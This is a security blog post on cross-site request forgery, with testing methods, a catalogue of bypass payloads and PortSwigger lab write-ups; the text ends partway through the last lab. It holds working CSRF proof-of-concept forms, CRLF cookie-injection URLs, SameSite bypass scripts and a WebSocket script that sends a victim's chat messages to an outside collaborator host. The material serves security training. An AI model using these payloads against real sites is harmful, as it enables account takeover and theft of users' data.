---
title: "Cross-Site Request Forgery (CSRF)"
date: 2026-12-06
draft: false
aliases:
  - /posts/csrf/
description: "Theory, testing methodology, bypass techniques and PortSwigger CSRF lab write-ups."
tags:
  - csrf
  - web
  - owasp
  - labs
categories:
  - methodology
---

## Description

Cross-Site Request Forgery (CSRF) is a vulnerability defined under [CWE-352](https://cwe.mitre.org/data/definitions/352.html). It falls under Broken Access Control (A01) in the [OWASP Top 10](https://owasp.org/Top10/).

CSRF happens when a website trusts a request just because the victim's browser sent it with a valid session cookie. The attacker does not need to steal the cookie. They only need to make the victim's browser send a request the victim never intended to make.

Think of it like this: the bank knows your face, not your handwriting. If someone hands the bank a withdrawal slip with your name on it, the bank pays out. CSRF is the attacker handing over that slip.

The key point: the attacker cannot read the response. They can only make the action happen.

The testing notes below are based on [HackTricks](https://hacktricks.wiki/pentesting-web/csrf-cross-site-request-forgery.html) and [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Cross-Site%20Request%20Forgery).

## Impact

- **Account takeover** - change the victim's email or password, then reset the account.
- **Money loss** - transfer funds, change bank details or place orders.
- **Privilege abuse** - perform admin actions as a logged-in administrator.
- **Data change** - update profile data, delete content or change settings.
- **Chained attacks** - combine CSRF with XSS to bypass token defenses completely.

## Conditions for a Successful CSRF

A CSRF attack only works when all three conditions are true. If one is missing, the attack fails.

| # | Condition | Meaning |
| :-- | :-- | :-- |
| 1 | **Relevant action** | The action must cause real damage. Changing an email or password is relevant. A logout or a language change is not, so those are usually not counted as successful CSRF even if they are vulnerable. |
| 2 | **Cookie-based session handling** | The app identifies the user only with a cookie. There is no other proof that the request came from the user. |
| 3 | **No unpredictable parameter** | Every value in the request can be guessed or controlled by the attacker. A valid CSRF token makes the request unpredictable, so it stops the attack. |

## How to Identify CSRF (Black Box and Grey Box)

### Black Box

1. Find every action that changes state: change email, change password, transfer money, add admin, delete account.
2. Check how the app identifies the user. If it only uses a session cookie, the request may be forgeable.
3. Look for a CSRF token in the request. Then test it:
   - Remove the token and resend.
   - Send an empty or invalid token.
   - Change the request method (POST to GET).
   - Use a token from another account.
   - Use the same token twice.
4. Check the `SameSite` attribute on the session cookie (`Lax`, `Strict`, `None`).
5. Check if the app validates `Referer` or `Origin`.
6. Build a PoC with Burp and confirm the action really happens.

### Grey Box

1. Read the code that generates and validates the CSRF token.
2. Confirm the token is tied to the user session, is random, and is checked on the server.
3. Confirm the token is validated for the correct HTTP method.
4. Check the cookie flags: `SameSite`, `Secure`, `HttpOnly`.

## CSRF Attack Techniques

The techniques below are collected from [HackTricks](https://hacktricks.wiki/pentesting-web/csrf-cross-site-request-forgery.html) and [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Cross-Site%20Request%20Forgery). Each one is a way to send the forged request or to get around a defense.

Read them in order: first the delivery methods, then the token bypasses, then SameSite and Referer bypasses, then the modern tricks.

### Basic PoC Form (Baseline)

This is the shape Burp generates. The script submits the form on page load, so the victim only has to visit the page. Every technique below is a variation of this idea.

```html
<html>
  <body>
    <form action="https://TARGET/change-email" method="POST">
      <input type="hidden" name="email" value="attacker@evil.com" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

## Delivery Methods (How the Request Is Sent)

### 1. HTML GET - Link Click

The simplest way. The victim clicks a link, and the browser sends the GET request with the cookie.

```html
<a href="http://www.example.com/api/setusername?username=CSRFd">Click Me</a>
```

### 2. HTML GET - No Interaction

The request fires as soon as the page loads. The victim does not click anything.

Many tags can send a GET. The most common is `<img>`:

```html
<img src="http://www.example.com/api/setusername?username=CSRFd">
```

Other tags that can send a GET automatically:

```html
<iframe src="..."></iframe>
<script src="..."></script>
<img src="..." alt="" />
<embed src="..." />
<audio src="..."></audio>
<video src="..."></video>
<source src="..." type="..." />
<video poster="..."></video>
<link rel="stylesheet" href="..." />
<object data="..."></object>
<body background="..."></body>
<div style="background: url('...');"></div>
<bgsound src="...">
<track src="..." kind="subtitles" />
<input type="image" src="..." alt="Submit Button" />
```

### 3. HTML POST - Form Submit (One Click)

Some actions only accept POST. Build a form and let the victim submit it.

```html
<form action="http://www.example.com/api/setusername" enctype="text/plain" method="POST">
  <input name="username" type="hidden" value="CSRFd" />
  <input type="submit" value="Submit Request" />
</form>
```

### 4. HTML POST - Auto-Submit (No Click)

The form submits itself. There are three common ways to trigger the submit:

```html
<form id="autosubmit" action="http://www.example.com/api/setusername" enctype="text/plain" method="POST">
  <input name="username" type="hidden" value="CSRFd" />
  <input type="submit" value="Submit Request" />
</form>

<script>
  document.getElementById("autosubmit").submit(); // Way 1
</script>
```

Other auto-submit tricks:

```html
<!-- Way 2: submit when an input gets focus -->
<input type="hidden" name="email" value="x@y.z" autofocus onfocus="document.forms[0].submit();" />

<!-- Way 3: submit when an image fails to load -->
<img src="x" onerror="document.forms[0].submit();" />
```

### 5. HTML POST - Through a Hidden Iframe

The form is sent inside a hidden iframe, so the page does not reload and the victim sees nothing.

```html
<html>
  <body>
    <iframe style="display:none" name="csrfframe"></iframe>
    <form method="POST" action="https://TARGET/change-email" id="csrfform" target="csrfframe">
      <input type="hidden" name="email" value="attacker@evil.com" />
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

### 6. HTML POST - Multipart With File Upload

If the action needs a file, you can build the file in JavaScript and submit it with the form.

```html
<script>
function launch(){
    const dT = new DataTransfer();
    const file = new File( [ "CSRF-filecontent" ], "CSRF-filename" );
    dT.items.add( file );
    document.xss[0].files = dT.files;
    document.xss.submit();
}
</script>

<form style="display:none" name="xss" method="post" action="https://TARGET/upload" enctype="multipart/form-data">
  <input id="file" type="file" name="file" />
  <input type="submit" value="" size="0" />
</form>
<button value="button" onclick="launch()">Submit Request</button>
```

### 7. JSON GET - Simple Request

If the API accepts a GET, a small XHR is enough.

```html
<script>
var xhr = new XMLHttpRequest();
xhr.open("GET", "http://www.example.com/api/currentuser");
xhr.send();
</script>
```

### 8. JSON POST - Simple Request

A form cannot send `application/json`, and XHR with JSON triggers a preflight. So send the JSON body as `text/plain` instead. Many backends still parse it.

```html
<script>
var xhr = new XMLHttpRequest();
xhr.open("POST", "http://www.example.com/api/setrole");
xhr.setRequestHeader("Content-Type", "text/plain");
xhr.send('{"role":"admin"}');
</script>
```

### 9. JSON POST - Autosubmit Form Trick

This sends JSON from a normal form using `enctype="text/plain"`. It also survives some browser tracking protections that block XHR.

```html
<form id="CSRF_POC" action="http://www.example.com/api/setrole" enctype="text/plain" method="POST">
  <!-- This input sends: {"role":admin, "other":"="} -->
  <input type="hidden" name='{"role":admin, "other":"' value='"} ' />
</form>
<script>
  document.getElementById("CSRF_POC").submit();
</script>
```

### 10. JSON POST - Complex Request

If the server really needs `application/json`, this works only when CORS does not block the preflight. Always test it.

```html
<script>
var xhr = new XMLHttpRequest();
xhr.open("POST", "http://www.example.com/api/setrole");
xhr.withCredentials = true;
xhr.setRequestHeader("Content-Type", "application/json;charset=UTF-8");
xhr.send('{"role":"admin"}');
</script>
```

### 11. Ajax / XHR / jQuery

You can send the request with plain XHR or jQuery. Set `withCredentials` so the cookie is included.

```html
<script>
var xhr = new XMLHttpRequest();
xhr.withCredentials = true;
xhr.open("POST", "http://www.example.com/api/setusername");
xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
xhr.send("username=abcd&status=on");
</script>

<script>
$.ajax({
  type: "POST",
  url: "https://www.example.com/api/setusername",
  data: "username=abcd&status=on"
});
</script>
```

### 12. CSRF With Socket.IO

If the app uses Socket.IO, the browser can open the socket and send an event for the victim.

```html
<script src="https://cdn.jsdelivr.net/npm/socket.io-client@2/dist/socket.io.js"></script>
<script>
  let socket = io("http://six.jh2i.com:50022/test");
  const username = "admin";

  socket.on("connect", () => {
    socket.emit("join", { room: username });
    socket.emit("my_room_event", { data: "!flag", room: username });
  });
</script>
```

### 13. Stored CSRF (HTML Injection or Rich Text)

If the site lets you save HTML (comments, profiles, rich-text editors), store a passive request. Every user who views the content triggers it.

```html
<img src="https://example.com/account/settings?newEmail=attacker@example.com" alt="">
```

If the CSRF token is global and not tied to a session, the same stored payload works for every victim.

## Token Bypass Techniques

### 14. Change POST to GET

Some apps check the token only on POST. If the endpoint also reads parameters from the query string, resend the same action as GET without the token.

```http
GET /index.php?module=Home&action=HomeAjax&file=HomeWidgetBlockList&widgetInfoList=[...] HTTP/1.1
```

### 15. Remove the Token

Some apps validate the token only when it is present. Remove the whole parameter, not just its value.

```html
<form action="https://example.com/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com" />
  <!-- no csrf field -->
</form>
```

### 16. Send an Empty Token

Some apps only check that the parameter exists. An empty value passes.

```http
POST /admin/users/role HTTP/2
Content-Type: application/x-www-form-urlencoded

username=guest&role=admin&csrf=
```

### 17. Token Not Tied to the Session

If tokens come from a global pool, log in with your own account, take a valid token, and use it against the victim. The server accepts it because it is valid, not because it belongs to the victim.

### 18. Method Override

Some frameworks accept a hidden `_method` field or an override header. Send a normal POST but tell the server to treat it as PUT, DELETE or PATCH.

```http
POST /users/delete HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin&_method=DELETE
```

Override headers to try: `X-HTTP-Method`, `X-HTTP-Method-Override`, `X-Method-Override`.

### 19. Custom Header Token Bypass

If the app protects the request with a custom header token, test two things:

- Send the request without the header and the token.
- Send a different token with the exact same length.

### 20. Token Duplicated in a Cookie (CRLF)

Some apps check that the token in the body equals the token in a cookie. If you can set a cookie on the victim (for example with CRLF injection), you control both values.

```html
<form action="https://example.com/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="asd@asd.asd" />
  <input type="hidden" name="csrf" value="tZqZzQ1tiPj8KFnO4FOAawq7UsYzDk8E" />
</form>
<img src="https://example.com/?search=term%0d%0aSet-Cookie:%20csrf=tZqZzQ1tiPj8KFnO4FOAawq7UsYzDk8E"
     onerror="document.forms[0].submit();" />
```

***Note: if the token is tied to the session cookie, this will not work - you would be attacking your own session.***

### 21. Steal the Token With XSS

A CSRF token stops CSRF, but it does not stop XSS. If you have XSS, read the token from the page and use it. You can also read it with dangling markup injection.

### 22. Steal the Token and Submit

With XSS, fetch the page that contains the token, read it, and send the action with it.

```javascript
function getTokenJS() {
  var xhr = new XMLHttpRequest();
  xhr.responseType = "document";
  xhr.withCredentials = true;
  xhr.open("GET", GET_URL, true);
  xhr.onload = function () {
    if (xhr.readyState === XMLHttpRequest.DONE && xhr.status === 200) {
      var page = xhr.response;
      var input = page.getElementById("token");
      submitFormWithTokenJS(input.value);
    }
  };
  xhr.send(null);
}
```

You can also do it with an iframe that reads the token, then submits a hidden form.

## SameSite Bypass Techniques

### 23. SameSite=Lax - Top-Level GET

`SameSite=Lax` still sends the cookie on a top-level GET navigation. So a GET link or a top-level redirect works. If the app only accepts POST, combine it with method override (`?_method=POST`).

### 24. SameSite=Strict - Client-Side Redirect

`SameSite=Strict` blocks the cookie on cross-site requests. The trick is to make the target site redirect itself. A client-side redirect (`location = ...`) runs on the target origin, so the follow-up request is same-site and carries the Strict cookie.

### 25. SameSite=Strict - Sibling Domain

Two subdomains of the same site are same-site, not cross-site. If you get XSS on `uploads.example.com`, a request to `app.example.com` is same-site, so the Strict cookie is sent. The Origin header still shows the sibling, but many apps do not check it strictly.

```html
<form id="csrf" method="POST" action="https://app.example.com/account/email">
  <input type="hidden" name="email" value="attacker@example.net">
</form>
<script>document.getElementById("csrf").submit()</script>
```

### 26. Lax-by-Default Recent-Cookie Window

Some browsers allow a top-level cross-site POST for a cookie that has no `SameSite` set and was created very recently (about two minutes). This only works on a freshly created cookie, not on one explicitly marked `SameSite=Lax`.

## Referer / Origin Bypass Techniques

### 27. Remove the Referer Header

Some apps check `Referer` only when it is present. Suppress it with a meta tag.

```html
<meta name="referrer" content="no-referrer">
```

### 28. Put the Trusted Domain in the URL

If the check is a simple "contains" match, put the trusted domain in your URL and send the full Referer with `unsafe-url`.

```html
<html>
  <head>
    <meta name="referrer" content="unsafe-url" />
  </head>
  <body>
    <form action="https://TARGET/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="asd@asd.asd" />
    </form>
    <script>
      history.pushState("", "", "?TARGET-DOMAIN");
      document.forms[0].submit();
    </script>
  </body>
</html>
```

### 29. Use a Lookalike Domain

Weak checks that match a prefix or suffix can be fooled with a lookalike host or URL:

```text
http://mal.net?orig=http://example.com     (URL ends with the trusted URL)
http://example.com.mal.net                 (URL starts with the trusted URL)
```

### 30. HEAD Method Bypass

Some routers send `HEAD` requests to the `GET` handler. If a GET is blocked, try the same request as `HEAD` - the action may still run, even though the body is hidden.

### 31. Content-Type Change

Servers sometimes parse the body differently per `Content-Type`. Try `application/x-www-form-urlencoded`, `multipart/form-data`, `text/plain`, `application/json`, `text/xml` and `application/xml`. The first three can be sent by a form without a preflight.

## Modern and Advanced Techniques

### 32. Client-Side CSRF (CSPT2CSRF)

Modern apps build requests in JavaScript from user input such as URL parameters, path segments, `postMessage` data or uploaded files. If you can control that input and it reaches `fetch()` or XHR, the browser sends a same-origin request. The cookies are sent, and any CSRF header the frontend adds is added for you.

Look for `../`, `%2e%2e/`, encoded slashes, or full attacker-controlled paths in the frontend code.

### 33. Upload Gadget for CSPT2CSRF

Upload a file that passes server validation but is still valid JSON for the frontend. When the frontend parses it and puts a field into an API path, viewing the file triggers an authenticated request.

```json
{"aaa":"WEBP","_id":"../../../../admin/users/promote"}
{"id":"../CSPT_PAYLOAD","%PDF":"1.4"}
```

### 34. Browser-to-Localhost CSRF

Do not only test the target site. Local agents, updaters and admin panels often run on `127.0.0.1` and trust the local machine. The victim's browser supplies the network position instead of a cookie.

```html
<iframe name="sink" hidden></iframe>
<form id="f" action="http://127.0.0.1:PORT/SENSITIVE_ROUTE" method="POST" target="sink">
  <input type="hidden" name="PARAMETER" value="HARMLESS_ACTION">
</form>
<script>document.getElementById("f").submit()</script>
```

### 35. Login CSRF

Force the victim to log in to an account you control. On its own the impact is low, but it becomes powerful when chained with stored XSS in that account.

```html
<form action="https://example.com/login" method="POST">
  <input type="hidden" name="username" value="attacker@example.com" />
  <input type="hidden" name="password" value="StrongPass123!" />
</form>
<script>
  history.pushState('', '', '/');
  document.forms[0].submit();
</script>
```

### 36. Blind CSRF

Sometimes you cannot see the response. Test for blind CSRF by checking the side effect from another session, an audit log, or a callback. The action happened even if you cannot read the page.

## Bypass Techniques

| Defense | Bypass | Example |
| :-- | :-- | :-- |
| **Token checked only on POST** | Send the same request as GET | Change the form `method` to `GET` |
| **Token checked only if present** | Remove the token parameter | Delete `csrf=...` from the form |
| **Token only checked to exist** | Send an empty token | `csrf=` |
| **Token not tied to session** | Use your own valid token for the victim | Put your `csrf` value in the PoC |
| **Token tied to a non-session cookie** | Inject your cookie with CRLF injection | `Set-Cookie: csrfKey=...` via `%0d%0a` |
| **Token duplicated in a cookie** | Send the same value in body and cookie | `csrf=test` in both places |
| **Custom header token** | Remove the header, or send a same-length token | Drop `X-CSRF-Token` |
| **Non-POST method protected** | Use a method override | `_method=DELETE`, `X-HTTP-Method-Override` |
| **SameSite=Lax** | Use a top-level GET with method override | `&_method=POST` in the URL |
| **SameSite=Strict** | Use a same-site redirect or sibling domain | Client-side redirect, XSS on a sibling |
| **Recently created cookie** | Use the Lax-allowing-unsafe window | Top-level POST within ~2 minutes |
| **Referer required** | Suppress the header | `<meta name="referrer" content="no-referrer">` |
| **Referer substring check** | Put the trusted domain in your URL | `history.pushState('', '', '/?TARGET-DOMAIN')` |
| **Referer prefix/suffix check** | Use a lookalike domain | `http://example.com.mal.net` |
| **GET blocked** | Send the request as HEAD | Routers often send HEAD to the GET handler |
| **Content-Type filtered** | Change the Content-Type | `text/plain`, `multipart/form-data`, `text/xml` |
| **Token protected** | Steal the token with XSS or dangling markup | Read the token, then submit |

## Tools Usage

- **Burp Suite Professional** - right click a request -> **Engagement tools -> Generate CSRF PoC**. It builds the HTML form for you. Use **Test in browser** to confirm, then paste the PoC into the exploit server.
- **Burp Repeater** - test token behavior: remove the token, change the method, reuse a token, swap tokens between sessions.
- **Browser DevTools** - inspect cookie attributes (`SameSite`, `Secure`, `HttpOnly`) in the **Application** tab.
- **Exploit server** (PortSwigger) - host the PoC page and deliver it to the victim. Always **Store** the exploit before delivering.

## PortSwigger CSRF Labs

### Lab: CSRF vulnerability with no defenses

**Goal :** Craft some HTML that uses a CSRF attack to change the viewer's email address, and upload it to your exploit server.

**Analysis :**

Check the three CSRF conditions against the lab:

1. **Relevant action** - the email change function is a relevant action.
2. **Cookie-based session** - the app uses a session cookie.
3. **No unpredictable parameter** - the email parameter is predictable, and there is no CSRF token.

All three conditions are met, so the lab is vulnerable.

**Exploitation :**

Right-click the request and choose **Engagement tools -> Generate CSRF PoC**. This creates the working script. Test it in the browser and change the email value. If the email changes, the PoC works.

**Payload (CSRF PoC) :**

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="https://0ae5003503d92648806c3f3c00d30033.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="<the email change place || &#64 means @ encoded>" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

![Lab 1 - the auto-submitting form changes the email](/images/CSRF/CSRF1.png)

Put the PoC in the exploit server with another email value, store it, and send it to the victim. The lab is solved.

### Lab: CSRF where token validation depends on request method

**Goal :** Use your exploit server to host an HTML page that uses a CSRF attack to change the viewer's email address.

**Analysis :**

Check the three conditions:

1. **Relevant action** - the email change function.
2. **Cookie-based session** - the app uses a session cookie.
3. **No unpredictable parameter** - with the GET method, the email can be changed without a valid CSRF token. The token is only checked on POST.

Because the token check depends on the request method, switching to GET bypasses it.

**Exploitation :**

Generate the CSRF PoC with Burp, as in the first lab. Test it in the browser. The email does not change. Now change the method to `GET` in the PoC, and it works.

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="https://0aa100b204c162b0807c030f00cb00db.web-security-academy.net/my-account/change-email" method="GET">
      <input type="hidden" name="email" value="admin&#64;ca" />
      <input type="hidden" name="csrf" value="hZIsJOKybE1uy7cVn1ww5ffq230jolIZ" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

![Lab 2 - the request method changed to GET](/images/CSRF/CSRF2.png)

Put the PoC in the exploit server and deliver it to the victim. The lab is solved.

### Lab: CSRF where token validation depends on token being present

**Goal :** Use your exploit server to host an HTML page that uses a CSRF attack to change the viewer's email address.

**Analysis :**

Check the three conditions:

1. **Relevant action** - the email change function.
2. **Cookie-based session** - the app uses a session cookie.
3. **No unpredictable parameter** - with the POST method, the email can be changed without a CSRF token.

This time the app blocks the GET bypass, but it does not check the token when the token is missing. So we simply remove the token and send a normal POST.

**Exploitation :**

Remove the `csrf` input from the PoC and keep the POST method.

**Payload (PoC) :**

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="https://0af700ff04e0249981203efa00a300c9.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="admin&#64;ca" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

![Lab 3 - the PoC with the token removed](/images/CSRF/CSRF3.png)

Put the PoC in the exploit server and deliver it to the victim. The lab is solved.

### Lab: CSRF where token is not tied to user session

**Goal :** Use your exploit server to host an HTML page that uses a CSRF attack to change the viewer's email address.

**Analysis :**

Check the three conditions:

1. **Relevant action** - the email change function.
2. **Cookie-based session** - the app uses a session cookie.
3. **No unpredictable parameter** - the CSRF token is not tied to the user session, so any valid token works.

To test this, log in first with `wiener:peter` and copy the CSRF token. Then log out. In a private window, log in again with `carlos:montoya`, take that account's email change request to Repeater, and paste wiener's CSRF token value. Hit send - the email changes.

This proves there is no link between the CSRF token and the session cookie.

**Exploitation :**

Because the token is not tied to the user, we can use our own token in the attack.

***Note: CSRF tokens are single-use, so you need to include a fresh one.***

**Payload (PoC) :**

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="https://0af900c804ec185081bd07a700ed0080.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="test1&#64;ca" />
      <input type="hidden" name="csrf" value="RodDRRghYoefNJCAmlKgl50M9yI7SvdL" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

![Lab 4 - using our own token](/images/CSRF/CSRF4-1.png)

As noted, the token value changes every time. Regenerate it by opening the page URL and copying the fresh token from the source with DevTools.

![Lab 4 - reading a fresh token](/images/CSRF/CSRF4-2.png)

Put the fresh token in the PoC, paste it into the exploit server, and send it. The lab is solved.

### Lab: CSRF where token is tied to non-session cookie

**Goal :** Use your exploit server to host an HTML page that uses a CSRF attack to change the viewer's email address.

**Analysis :**

Check the three conditions:

1. **Relevant action** - the email change function.
2. **Cookie-based session** - the app uses a session cookie.
3. **No unpredictable parameter** - the token is validated, but it is tied to a separate cookie, not the session.

**Testing CSRF tokens :**

1. Remove the CSRF token and see if the app accepts the request.
2. Change the request method from POST to GET.
3. Check whether the CSRF token is tied to the user session.

**Testing the CSRF token and CSRF cookie :**

1. Check if the token is tied to the CSRF cookie:
   - Submit an invalid CSRF token.
   - Submit a valid CSRF token from another user.
2. Submit a valid token and cookie from another user. If the email changes, the pair is not tied to the session.

***Note: every exploit below must use the `wiener` session cookie and `csrfKey`.***

**Exploitation :**

To exploit this, we need to inject our own `csrfKey` cookie into the victim's session. We do this with a CRLF injection that sets a cookie.

Remember it like this: CRLF (`%0d%0a`) lets us add new lines, and a new line can start a new `Set-Cookie` header.

```html
/?search=test%0d%0aSet-Cookie:%20csrfKey=CurrentUsercsrfKey%3b%20SameSite=None
```

![Lab 5 - injecting the csrfKey cookie](/images/CSRF/CSRF5-1.png)

Now build the PoC with that flaw plus the email change function.

**Payload (PoC) :**

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="https://0aee009103ff7d2081f74d66005500e7.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="admin02&#64;ca" />
      <input type="hidden" name="csrf" value="ESyCqvxztaNhn87RVQitrKgRIdXFpiYN" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

Delete the `<script>` part and replace it with the cookie injection payload.

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="https://0aee009103ff7d2081f74d66005500e7.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="attacker&#64;ca" />
      <input type="hidden" name="csrf" value="ESyCqvxztaNhn87RVQitrKgRIdXFpiYN" />
      <input type="submit" value="Submit request" />
    </form>
    <img src="https://0aee009103ff7d2081f74d66005500e7.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrfKey=LGx16mAbBStAUieKAcRmXIoHJie7ZnSd%3b%20SameSite=None" onerror="document.forms[0].submit()">
  </body>
</html>
```

![Lab 5 - the image injects the cookie, then submits the form](/images/CSRF/CSRF5-2.png)

Put this in the exploit server and deliver it to the victim. The lab is solved.

### Lab: CSRF where token is duplicated in cookie

**Goal :** Use your exploit server to host an HTML page that uses a CSRF attack to change the viewer's email address.

**Analysis :**

Check the three conditions:

1. **Relevant action** - the email change function.
2. **Cookie-based session** - the app uses a session cookie.
3. **No unpredictable parameter** - the token is duplicated in a cookie, so we control both values.

**Testing CSRF tokens :**

1. Remove the CSRF token and see if the app accepts the request.
2. Change the request method from POST to GET.
3. Check whether the CSRF token is tied to the user session.

**Testing the CSRF token and CSRF cookie :**

1. Check if the token is tied to the CSRF cookie:
   - Submit an invalid CSRF token.

When we submit the same invalid value in both the body and the cookie, it works. The app only checks that the two values match.

![Lab 6 - the same value in body and cookie is accepted](/images/CSRF/CSRF6-1.png)

**Exploitation :**

Like the previous lab, we inject a cookie with CRLF injection, then send a matching value in the form.

```html
/?search=hat%0d%0aSet-Cookie:%20csrf=UsercsrfKey%3b%20SameSite=None
```

![Lab 6 - injecting the duplicated csrf cookie](/images/CSRF/CSRF6-2.png)

Build the PoC with that flaw plus the email change function.

**Payload (PoC) :**

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="https://0aee009103ff7d2081f74d66005500e7.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="admin02&#64;ca" />
      <input type="hidden" name="csrf" value="ESyCqvxztaNhn87RVQitrKgRIdXFpiYN" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

Delete the `script` part and use this instead.

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="https://0a6200b50389ee3c80d5036600dc00eb.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="gadak&#64;ca" />
      <input type="hidden" name="csrf" value="test" />
      <input type="submit" value="Submit request" />
    </form>
    <img src="https://0a6200b50389ee3c80d5036600dc00eb.web-security-academy.net/?search=hat%0d%0aSet-Cookie:%20csrf=test%3b%20SameSite=None" onerror="document.forms[0].submit()">
  </body>
</html>
```

Put this in the exploit server and deliver it to the victim. The lab is solved.

### Lab: SameSite Lax bypass via method override

**Goal :** Perform a CSRF attack that changes the victim's email address.

**Analysis :**

Check the three conditions:

1. **Relevant action** - the email change function.
2. **Cookie-based session** - the app uses a session cookie.
3. **No unpredictable parameter** - there is no CSRF token.

There is no CSRF token attached to the request. So we try the first lab's method: change the request method to bypass the CSRF defense.

But it does not work this time. The reason is the `SameSite` cookie attribute.

**What SameSite=Lax means (beginner explanation) :**

`SameSite` tells the browser when to send the cookie on requests that come from another site.

- `Lax` - the cookie is sent on top-level GET navigations, but not on cross-site POST requests.
- `Strict` - the cookie is never sent on cross-site requests.
- `None` - the cookie is always sent.

With `Lax`, our auto-submitted POST form has no cookie, so the request is treated as unauthenticated and fails. But a top-level GET navigation still carries the cookie.

So we change the request to a GET navigation. The app only accepts POST, but if it supports **method override**, we can add `&_method=POST` to make the server treat the GET as POST. The browser sees a normal GET (cookie sent), and the server sees a POST (action allowed).

**Exploitation :**

Add `&_method=POST` to the email change URL. Open it with a redirect, and the email changes.

![Lab 7 - the GET request with _method=POST succeeds](/images/CSRF/CSRF7-1.png)

**Payload :**

```javascript
<script>
document.location="lab_url/emailChangefunctionPayloadPath";
</script>
```

![Lab 7 - the delivered payload](/images/CSRF/CSRF7-2.png)

Put it in the exploit server -> view exploit -> if the email changes, it works. Then deliver it to the victim. The lab is solved.

### Lab: SameSite Strict bypass via client-side redirect

**Goal :** Perform a CSRF attack that changes the victim's email address.

**Analysis :**

Check the three conditions:

1. **Relevant action** - the email change function.
2. **Cookie-based session** - the app uses a session cookie.
3. **No unpredictable parameter** - there is no CSRF token.

When we inspect the cookie, we see `Secure; HttpOnly; SameSite=Strict`. This is stronger than Lax and tries to stop cross-site requests completely.

![Lab 8 - the cookie is SameSite=Strict](/images/CSRF/CSRF8-1.png)

We can change the request method to `GET` and the email changes. But that alone is not enough for the attack.

**Why a direct request does not work :**

With `SameSite=Strict`, the cookie is **never** sent on a cross-site request. So when the victim loads our exploit page and we redirect them to the target, the request has no session cookie. The app sees an anonymous user, and the attack fails. Changing the method does not fix this - the cookie is still missing.

The solution is to make the **target site itself** start the second request. A request started by the target origin is same-site, so the Strict cookie is sent.

**Exploitation :**

We look for a client-side redirect on the target. The `/post/comment/confirmation?postId=1` page reads `postId` and runs `window.location = '/post/' + postId`. Because that redirect runs inside the target origin, the follow-up request is same-site and carries the Strict cookie.

We use path traversal in `postId` to turn the redirect into the change-email endpoint. In Burp, right click -> open in browser -> copy the link -> wait a few minutes, and the email changes.

![Lab 8 - the client-side redirect reaches the email endpoint](/images/CSRF/CSRF8-2.png)

***Note: we need to URL-encode the payload to reach `../../my-account/change-email?email=admin1%40ca&submit=1`.***

**Payload :**

```javascript
<script>
location.href = "https://0a4700240353587a80a62183009b00f0.web-security-academy.net/post/comment/confirmation?postId=1/../../my-account/change-email%3Femail%3Dadmin2%2540ca%26submit%3D1";
</script>
```

***Note: we put `1` before the path traversal because the page prepends `/post/comment/confirmation?postId=1/`. The site's script reads `postId` and runs `window.location = '/post/' + postId`, so the `1` keeps the path valid while `../..` climbs back to the root.***

Put this in the exploit server and deliver it to the victim. The lab is solved.

### Lab: SameSite Strict bypass via sibling domain

**Goal :** To solve the lab, log in to the victim's account.

**Analysis :**

**How we approach this lab  :**

The lab has a chat feature. The chat runs over a WebSocket, and the messages contain the password we need. A direct cross-site request fails because the session cookie is `SameSite=Strict`.

Here is the key: `SameSite` works on the **site**, not the exact host. Two subdomains of the same domain (for example `cms.example.com` and `www.example.com`) are **same-site**. So if we run JavaScript on a sibling subdomain, requests to the main site are same-site and the Strict cookie is sent.

First, we test the WebSocket from our own browser to confirm the chat works. Then we find a sibling CMS subdomain with XSS in the username field. Our payload runs there, in the victim's browser. It opens the WebSocket to the main site and sends the chat to our Collaborator.

**Payload :**

```javascript
<script>
    var ws = new WebSocket('wss://lab_url/chat');
    ws.onopen = function() {
        ws.send("READY");
    };

    ws.onmessage = function(event) {
        fetch('https://collaborator.domain',
        {method: 'POST', mode: 'no-cors', body: event.data})
    }
</script>
```

**How the script works  :**

1. It opens a WebSocket to the lab's chat endpoint. Because the script runs on the sibling domain, the browser treats this as same-site and sends the Strict cookie.
